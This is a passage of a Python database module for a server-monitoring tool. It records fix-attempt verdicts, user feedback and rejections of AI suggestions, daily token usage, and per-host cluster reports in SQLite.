            conn.close()
        return [dict(zip(_FIX_COLS, r)) for r in rows]
    except Exception as e:
        logger.error(f"get_fix_attempts: {e}")
        return []


def close_fix_attempt(attempt_id: int, status: str, detail: str = '') -> bool:
    """486: Closes an attempt with a verdict.

    The `status='pending'` condition prevents double evaluation if the scheduler
    and a manual verification from the UI hit at the same time.
    """
    from datetime import datetime, timezone
    with db_lock:
        try:
            conn = _get_conn()
            cur = conn.execute(
                "UPDATE fix_attempts SET status=?, verdict_detail=?, verified_at=? "
                "WHERE id=? AND status='pending'",
                (str(status)[:16], str(detail)[:500],
                 datetime.now(timezone.utc).isoformat(), int(attempt_id)))
            conn.commit()
            changed = cur.rowcount
            conn.close()
            return changed > 0
        except Exception as e:
            logger.error(f"close_fix_attempt: {e}")
            return False


def _suggestion_hash(text: str) -> str:
    """Fingerprint of a proposal for comparing "this was already rejected once"."""
    import hashlib
    norm = ' '.join(str(text or '').lower().split())
    return hashlib.sha256(norm.encode()).hexdigest()[:24] if norm else ''


def record_ai_feedback(kind: str, rating: str, suggestion: str = '', problem_key: str = '',
                       plugin_name: str = '', host: str = '', reason: str = '',
                       username: str = '') -> bool:
    """526/527: Stores a rating of an AI answer or a rejection of a proposal."""
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute(
                "INSERT INTO ai_feedback (kind, rating, problem_key, plugin_name, host, "
                "suggestion, suggestion_hash, reason, username) VALUES (?,?,?,?,?,?,?,?,?)",
                (str(kind)[:32], str(rating)[:16], str(problem_key)[:200],
                 str(plugin_name)[:100], str(host)[:100], str(suggestion)[:1000],
                 _suggestion_hash(suggestion), str(reason)[:500], str(username)[:64])
            )
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"record_ai_feedback: {e}")
            return False


def was_suggestion_rejected(suggestion: str, plugin_name: str = '') -> dict | None:
    """527: Was this proposal already rejected? Returns the last rejection or None.

    A fingerprint of the normalised text is compared, so minor formatting differences
    (spaces, letter case) do not cause the proposal to be offered again.
    """
    h = _suggestion_hash(suggestion)
    if not h:
        return None
    try:
        conn = _get_conn()
        try:
            row = conn.execute(
                "SELECT reason, username, created_at, COUNT(*) FROM ai_feedback "
                "WHERE suggestion_hash=? AND rating IN ('down','rejected') "
                "AND (?='' OR plugin_name=?) "
                "GROUP BY suggestion_hash ORDER BY created_at DESC LIMIT 1",
                (h, plugin_name or '', plugin_name or '')
            ).fetchone()
        finally:
            conn.close()
        if not row:
            return None
        return {"reason": row[0], "by": row[1], "at": row[2], "times": row[3]}
    except Exception as e:
        logger.debug(f"was_suggestion_rejected: {e}")
        return None


def get_ai_feedback_stats(days: int = 30) -> dict:
    """526: AI quality summary — how many answers were useful."""
    try:
        conn = _get_conn()
        try:
            rows = conn.execute(
                "SELECT kind, rating, COUNT(*) FROM ai_feedback "
                "WHERE created_at > datetime('now', ?) GROUP BY kind, rating",
                (f'-{int(days)} days',)
            ).fetchall()
            recent = conn.execute(
                "SELECT kind, rating, host, plugin_name, substr(suggestion,1,120), "
                "reason, username, created_at FROM ai_feedback "
                "ORDER BY id DESC LIMIT 20"
            ).fetchall()
        finally:
            conn.close()
    except Exception as e:
        logger.error(f"get_ai_feedback_stats: {e}")
        return {"by_kind": {}, "totals": {}, "recent": []}

    by_kind: dict = {}
    totals: dict = {}
    for kind, rating, cnt in rows:
        by_kind.setdefault(kind, {})[rating] = cnt
        totals[rating] = totals.get(rating, 0) + cnt
    good = totals.get('up', 0) + totals.get('applied', 0)
    bad = totals.get('down', 0) + totals.get('rejected', 0)
    cols = ['kind', 'rating', 'host', 'plugin_name', 'suggestion', 'reason', 'username', 'created_at']
    return {
        "by_kind": by_kind, "totals": totals, "days": days,
        "useful_pct": round(good / (good + bad) * 100, 1) if (good + bad) else None,
        "recent": [dict(zip(cols, r)) for r in recent],
    }


_token_stats_lock = threading.Lock()

def record_token_usage(tokens_in: int, tokens_out: int):
    """435: Adds AI tokens to the daily statistics (kv_settings 'ai_token_stats', 30 days).
    Shared between chat_service.execute_ollama and the ollama_service queue worker."""
    if not (tokens_in or tokens_out):
        return
    with _token_stats_lock:
        try:
            raw = get_setting('ai_token_stats')
            stats = json.loads(raw) if raw else {}
            today = datetime.now().strftime('%Y-%m-%d')
            day = stats.setdefault(today, {"in": 0, "out": 0, "requests": 0})
            day["in"] += int(tokens_in)
            day["out"] += int(tokens_out)
            day["requests"] += 1
            for k in sorted(stats)[:-30]:
                del stats[k]
            set_setting('ai_token_stats', json.dumps(stats))
        except Exception as e:
            logger.debug(f"record_token_usage: {e}")


def save_cluster_host(host: str, data: dict) -> bool:
    """Stores the latest cluster_host report of one agent (load/top users/IPMI/site test).

    Overwritten each time: unlike posture this legitimately changes every cycle (load average), so there is
    nothing to deduplicate. Rejected past a sanity size limit, same reasoning as posture."""
    if not host or not isinstance(data, dict):
        return False
    raw = json.dumps(data)
    if len(raw) > 20000:
        logger.warning(f"save_cluster_host: payload for {host} too large ({len(raw)} bytes), dropped")
        return False
    now = datetime.now(timezone.utc).isoformat()
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("INSERT OR REPLACE INTO cluster_host VALUES (?,?,?)", (host, raw, now))
            return True
        except Exception as e:
            logger.error(f"DB Error save_cluster_host: {e}")
            return False


def get_cluster_host(host: str):
    """{data, updated_at} for one host, or None when nothing was ever reported."""
    try:
        conn = _get_conn()
        row = conn.execute("SELECT data, updated_at FROM cluster_host WHERE host = ?", (host,)).fetchone()
        if not row:
            return None
        return {"data": json.loads(row[0]), "updated_at": row[1]}
    except Exception as e:
        logger.error(f"DB Error get_cluster_host: {e}")
        return None
